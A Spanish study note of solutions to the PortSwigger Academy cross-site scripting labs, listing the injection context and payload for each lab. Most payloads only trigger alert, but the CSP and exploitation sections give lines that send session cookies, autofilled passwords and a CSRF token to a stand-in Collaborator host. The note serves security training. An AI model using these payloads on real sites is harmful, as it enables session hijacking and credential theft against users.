---
tipo: fuente
autor: "PortSwigger"
url: "https://portswigger.net/web-security/cross-site-scripting"
formato: curso
leido: 
aliases:
  - PortSwigger XSS
tags:
  - dominio/web
---

# @portswigger-xss-labs

## De qué va

Academy de PortSwigger, módulo **Cross-site scripting**. ~30 labs por tipo (reflejado/almacenado/DOM), por contexto de salida (HTML, atributo, string JS, template literal) y por bypass (tags/atributos bloqueados, escape de comillas, CSP). Ejes en [[MOC - Cross-site scripting]].

El criterio de cuándo cada tipo y qué impacto perseguir se escribe uno; acá quedan contexto y vector de cada lab. La colección de payloads (XSS cheat sheet) alimenta las matrices, no se copia entera.

## Progresión del módulo

Contexto sin codificar (reflejado, almacenado) → DOM por sink (document.write, innerHTML, jQuery, AngularJS) → contextos que exigen romper (atributo, string JS, template literal) → filtros (tags/atributos bloqueados, SVG, canonical link) → escape de comillas/backslash → CSP (dangling markup, bypass) → explotación (robo de cookie/credenciales, CSRF).

## Labs — contexto sin codificar

### Reflected XSS into HTML context with nothing encoded

> [!example]- Solución
> **Aísla:** reflejado, contexto HTML → [[XSS - reflejado]]
>
> 1. La búsqueda (`GET /?search=...`) refleja el término tal cual dentro del HTML, sin codificar.
> 2. En contexto HTML puro, un `<script>` se ejecuta directo.
> 3. **Payload** (en `search`): `<script>alert(1)</script>`.
> 4. **Confirma:** salta el `alert`.

^reflejado-html

### Stored XSS into HTML context with nothing encoded

> [!example]- Solución
> **Aísla:** almacenado → [[XSS - almacenado]]
>
> 1. El blog permite comentar; el comentario se guarda y se muestra a quien abra el post, sin codificar.
> 2. Mismo contexto HTML que el reflejado, pero persiste: lo ejecuta cada visitante.
> 3. **Payload** (en el comentario): `<script>alert(1)</script>`.
> 4. **Confirma:** al recargar el post, salta el `alert`.

^almacenado-html

## Labs — DOM por sink

### DOM XSS in document.write sink using source location.search

> [!example]- Solución
> **Aísla:** DOM, sink document.write → [[XSS - DOM-based]]
>
> 1. JS del cliente lee `location.search` y lo pasa a `document.write` dentro del `src` de una `<img>`.
> 2. Estoy dentro de un atributo entre comillas: primero cierro la comilla y el tag, después inyecto un elemento que ejecute.
> 3. **Payload** (en `search`): `"><svg onload=alert(1)>`.
> 4. **Confirma:** salta el `alert`.

^dom-documentwrite

### DOM XSS in innerHTML sink using source location.search

> [!example]- Solución
> **Aísla:** [[XSS - DOM-based]]
>
> 1. El término de búsqueda va a `innerHTML`. `innerHTML` **no** ejecuta `<script>` insertado dinámicamente.
> 2. Uso un elemento con manejador de evento que dispare solo (no requiere `<script>`).
> 3. **Payload** (en `search`): `<img src=x onerror=alert(1)>`.
> 4. **Confirma:** la imagen falla, corre `onerror`, salta el `alert`.

^dom-innerhtml

### DOM XSS in jQuery anchor href attribute sink using location.search

> [!example]- Solución
> **Aísla:** [[XSS - DOM-based]]
>
> 1. jQuery toma el parámetro `returnPath` y lo escribe en el `href` de un `<a>` con `$(...).attr('href', ...)`.
> 2. Un `href` acepta el esquema `javascript:`, que ejecuta al clickear.
> 3. **Payload** (en `returnPath`): `javascript:alert(document.cookie)`.
> 4. **Confirma:** clickear el "back" ejecuta el `alert`.

^dom-jquery-href

### DOM XSS in jQuery selector sink using a hashchange event

> [!example]- Solución
> **Aísla:** [[XSS - DOM-based]]
>
> 1. En `hashchange`, el JS hace `$(location.hash)` — mete el fragmento en un **selector** jQuery, que con cierto formato crea un elemento.
> 2. Entrego desde el exploit server un iframe que, al cargar, cambia el hash a un elemento con manejador.
> 3. **Payload** (en el exploit server): `<iframe src="https://TARGET/#" onload="this.src+='<img src=x onerror=print()>'"></iframe>`.
> 4. **Confirma:** la víctima ejecuta `print()`.

^dom-jquery-hashchange

### DOM XSS in AngularJS expression

> [!example]- Solución
> **Aísla:** [[XSS - DOM-based]]
>
> 1. La página usa AngularJS; el input cae en una zona con binding `ng-app`, donde `{{ }}` evalúa expresiones Angular.
> 2. Escapo del sandbox de Angular con el truco del `constructor` para ejecutar JS arbitrario.
> 3. **Payload** (en `search`): `{{$on.constructor('alert(1)')()}}`.
> 4. **Confirma:** salta el `alert`.

^dom-angularjs

### Reflected DOM XSS

> [!example]- Solución
> **Aísla:** [[XSS - DOM-based]]
>
> 1. El server refleja el término dentro de una respuesta JSON que el cliente parsea y pasa a `eval`.
> 2. Rompo el string JSON y la llamada a `eval` para que mi código quede como sentencia válida.
> 3. **Payload** (en `search`): `\"-alert(1)}//`.
> 4. **Confirma:** salta el `alert`.

^reflejado-dom

### Stored DOM XSS

> [!example]- Solución
> **Aísla:** [[XSS - DOM-based]]
>
> 1. El comentario se muestra vía JS que intenta neutralizar `<>` con un `replace` roto (solo reemplaza la primera ocurrencia / mal anclado).
> 2. Aprovecho que el saneo no cubre todos los casos para colar un elemento con evento.
> 3. **Payload** (en el comentario): `<img src=x onerror=alert(1)>`.
> 4. **Confirma:** al mostrar el comentario, salta el `alert`.

^almacenado-dom

## Labs — romper el contexto

### Reflected XSS into attribute with angle brackets HTML-encoded

> [!example]- Solución
> **Aísla:** contexto de atributo → [[XSS - reflejado]]
>
> 1. El término cae dentro de un atributo (`value="..."`) y los `<` `>` vienen HTML-encoded: no puedo abrir un tag nuevo.
> 2. Pero las comillas no se codifican: cierro el atributo y agrego un manejador de evento al mismo tag.
> 3. **Payload** (en `search`): `"><` no sirve; uso `" autofocus onfocus=alert(1) x="`.
> 4. **Confirma:** `autofocus` enfoca el campo al cargar, dispara `onfocus`, salta el `alert`.

^atributo-angle-encoded

### Stored XSS into anchor href attribute with double quotes HTML-encoded

> [!example]- Solución
> **Aísla:** [[XSS - almacenado]]
>
> 1. El campo "website" del comentario se guarda y se pinta como `href` de un `<a>`. Las comillas dobles están codificadas: no puedo salir del atributo.
> 2. No hace falta salir: el esquema `javascript:` en un `href` ejecuta al clickear.
> 3. **Payload** (en website): `javascript:alert(1)`.
> 4. **Confirma:** clickear el nombre del autor ejecuta el `alert`.

^href-almacenado

### Reflected XSS into a JavaScript string with angle brackets HTML-encoded

> [!example]- Solución
> **Aísla:** contexto string JS → [[XSS - reflejado]]
>
> 1. El término cae dentro de un string JS (`var x = '...'`) y los `<>` están codificados: no puedo salir al HTML con un tag.
> 2. Rompo el string y la sentencia desde adentro del propio JS.
> 3. **Payload** (en `search`): `'-alert(1)-'` (o `'};alert(1)//`).
> 4. **Confirma:** salta el `alert`.

^string-js-angle-encoded

### DOM XSS in document.write sink inside a select element

> [!example]- Solución
> **Aísla:** [[XSS - DOM-based]]
>
> 1. `document.write` escribe el `storeId` (de `location.search`) dentro de un `<select>`/`<option>`. Estoy encerrado en el select.
> 2. Primero cierro `option` y `select`, después inyecto el elemento con evento.
> 3. **Payload** (en `storeId`): `</option></select><img src=x onerror=alert(1)>`.
> 4. **Confirma:** salta el `alert`.

^dom-select

## Labs — filtros de tags/atributos

### Reflected XSS with most tags and attributes blocked

> [!example]- Solución
> **Aísla:** filtro de tags → [[XSS - bypass de filtros]]
>
> 1. Un WAF bloquea casi todos los tags y atributos. Primero **enumero** qué pasa: Burp Intruder con la lista de tags, y sobre el que sobreviva, otra pasada con eventos.
> 2. En este lab sobrevive `<body>` con el evento `onresize`.
> 3. Entrego desde el exploit server un iframe que al cargar fuerza un resize: `<iframe src="https://TARGET/?search=%22%3E%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'></iframe>`.
> 4. **Confirma:** la víctima ejecuta `print()`. (La solución exacta puede variar según lo que permita el filtro hoy.)

^filtro-tags

### Reflected XSS with all tags blocked except custom ones

> [!example]- Solución
> **Aísla:** [[XSS - bypass de filtros]]
>
> 1. Se bloquean todos los tags estándar, pero un **tag custom** (inventado) pasa.
> 2. Le pongo `onfocus` + `autofocus`, y como `autofocus` solo no basta en algunos casos, disparo el foco por fragmento (`#x`) con `tabindex`.
> 3. Entrego: `<script>location='https://TARGET/?search=<xss id=x onfocus=alert(document.cookie) tabindex=1>#x'</script>`.
> 4. **Confirma:** el navegador salta al elemento, lo enfoca y ejecuta.

^filtro-custom-tags

### Reflected XSS with some SVG markup allowed

> [!example]- Solución
> **Aísla:** [[XSS - bypass de filtros]]
>
> 1. El filtro deja pasar algo de SVG. Enumero (Intruder) qué tags SVG y qué atributos de evento sobreviven.
> 2. Sobrevive `<animatetransform>` con `onbegin` (o `<image href onerror>`).
> 3. **Payload** (en `search`): `<svg><animatetransform onbegin=alert(1)>`.
> 4. **Confirma:** salta el `alert`.

^filtro-svg

### Reflected XSS in canonical link tag

> [!example]- Solución
> **Aísla:** [[XSS - bypass de filtros]]
>
> 1. El parámetro se refleja dentro de `<link rel="canonical" href="...">`. No hay contexto para tags ni eventos clásicos, pero puedo agregar atributos al `<link>`.
> 2. Uso `accesskey` para registrar un atajo de teclado que dispare `onclick`.
> 3. **Payload** (en la URL): `/?'accesskey='x'onclick='alert(1)`.
> 4. **Confirma:** la combinación de acceso (p. ej. `ALT+SHIFT+X`) ejecuta el `alert`.

^canonical-link

## Labs — escape de comillas

### Reflected XSS into a JavaScript string with single quote and backslash escaped

> [!example]- Solución
> **Aísla:** [[XSS - reflejado]]
>
> 1. Estoy en un string JS; la app escapa `'` y `\`, así que no puedo cerrar el string ni neutralizar el escape.
> 2. Pero **no** codifica `</script>`: el parser HTML corta el bloque script apenas lo ve, sin importar que esté "dentro" de un string.
> 3. **Payload** (en `search`): `</script><script>alert(1)</script>`.
> 4. **Confirma:** salta el `alert`.

^escape-quote-backslash

### Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped

> [!example]- Solución
> **Aísla:** [[XSS - reflejado]]
>
> 1. Peor caso: `<>` y `"` codificados, `'` escapado con `\`. No puedo salir con tag ni cerrar el string normalmente.
> 2. La app antepone `\` a mi `'`; si yo mando `\'`, la app lo convierte en `\\'` → el `\\` es un backslash literal y la comilla queda **libre** para cerrar el string.
> 3. **Payload** (en `search`): `\'-alert(1)//`.
> 4. **Confirma:** salta el `alert`.

^escape-doble

### Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped

> [!example]- Solución
> **Aísla:** [[XSS - almacenado]]
>
> 1. El website del comentario cae en un atributo `onclick='...'`. Están codificados/escapados comillas, `<>` y `\`.
> 2. Los atributos HTML **decodifican entidades** antes de que el JS corra: codifico mi payload como entidades HTML y el navegador lo reconstruye dentro del `onclick`.
> 3. **Payload** (en website): `http://foo?&apos;);alert(1)//` escrito como entidades → `http://foo?&#x27;&#x29;;alert&#x28;1&#x29;//`.
> 4. **Confirma:** clickear el enlace ejecuta el `alert`.

^onclick-entidades

### Reflected XSS into a template literal with angle brackets, single, double quotes, backslash and backticks Unicode-escaped

> [!example]- Solución
> **Aísla:** [[XSS - reflejado]]
>
> 1. El input cae dentro de un **template literal** (backticks). Todo lo "peligroso" está Unicode-escaped… menos que un template literal interpola `${...}`.
> 2. No necesito comillas ni tags: la interpolación ejecuta la expresión.
> 3. **Payload** (en `search`): `${alert(1)}`.
> 4. **Confirma:** salta el `alert`.

^template-literal

## Labs — CSP

### Reflected XSS protected by very strict CSP, with dangling markup attack

> [!example]- Solución
> **Aísla:** dangling markup → [[XSS - dangling markup injection]]
>
> 1. CSP estricta impide ejecutar scripts, pero puedo inyectar HTML. Objetivo: robar el token CSRF del formulario de cambio de email sin ejecutar JS.
> 2. **Dangling markup:** inyecto markup que deja un atributo abierto (p. ej. `<img src='//COLLAB?`), de modo que el navegador manda a Collaborator todo el HTML hasta la próxima comilla — incluido el token.
> 3. Con el token capturado, armo un CSRF que cambia el email de la víctima.
> 4. **Confirma:** el email de la cuenta queda cambiado; el token llegó por Collaborator.

^csp-dangling

### Reflected XSS protected by CSP, with CSP bypass

> [!example]- Solución
> **Aísla:** bypass de CSP → [[XSS - CSP]]
>
> 1. La CSP se arma en parte con un parámetro reflejado de la request, lo que me deja **inyectar directivas**.
> 2. Agrego `script-src 'unsafe-inline'` a la política vía ese parámetro, habilitando scripts inline.
> 3. **Payload** (en la URL): `&token=;script-src 'unsafe-inline'` + `<script>alert(1)</script>` en el punto reflejado.
> 4. **Confirma:** salta el `alert` pese a la CSP.

^csp-bypass

## Labs — explotación

### Exploiting cross-site scripting to steal cookies

> [!example]- Solución
> **Aísla:** impacto, robo de sesión → [[XSS - a robo de sesión]]
>
> 1. Hay un XSS almacenado en los comentarios. Lo uso para exfiltrar la cookie de sesión de quien abra el post.
> 2. **Payload** (en el comentario): `<script>fetch('https://COLLAB?c='+document.cookie)</script>`.
> 3. En Collaborator llega la cookie de la víctima (admin); la cargo en mi navegador para suplantar.
> 4. **Confirma:** sesión secuestrada. (No sirve si la cookie es `HttpOnly`.)

^exfil-cookie

### Exploiting cross-site scripting to capture passwords

> [!example]- Solución
> **Aísla:** [[XSS - a robo de sesión]]
>
> 1. XSS almacenado. Aprovecho el **autocompletado** de contraseñas del navegador: si inyecto un formulario de login, el gestor rellena usuario y password.
> 2. **Payload** (en el comentario): un `<input name=username>` + `<input type=password name=password onchange="fetch('https://COLLAB?creds='+btoa(this.value))">`.
> 3. El navegador de la víctima autocompleta y el `onchange` exfiltra el password.
> 4. **Confirma:** llegan las credenciales a Collaborator.

^captura-password

### Exploiting cross-site scripting to perform CSRF

> [!example]- Solución
> **Aísla:** XSS → CSRF → [[MOC - CSRF]]
>
> 1. XSS almacenado y el cambio de email está protegido por token CSRF — pero desde el XSS (mismo origen) puedo **leer** ese token del DOM.
> 2. **Payload** (en el comentario): script que hace `GET /my-account` para extraer el token, luego `POST /my-account/change-email` con el token y el email del atacante.
> 3. **Confirma:** el email de quien abre el post queda cambiado.

^xss-a-csrf

## Qué me llevo

- [ ] Validar → [[XSS - reflejado]] · [[XSS - almacenado]] · [[XSS - DOM-based]] · [[XSS - CSP]] · [[XSS - dangling markup injection]] · [[XSS - bypass de filtros]] (`probado:` → fecha, `contexto: portswigger-academy`)
- [ ] Payloads por contexto y por filtro → [[XSS payloads por contexto - matriz de referencia]]

## Notas

Los labs enseñan contexto y bypass; el criterio de cuándo cada tipo es del MOC. [[XSS - mutation XSS]] sale de otras fuentes (no hay lab mXSS estándar). Los labs con enumeración por Intruder (tags/atributos bloqueados, SVG) pueden cambiar de solución exacta según lo que PortSwigger permita hoy.
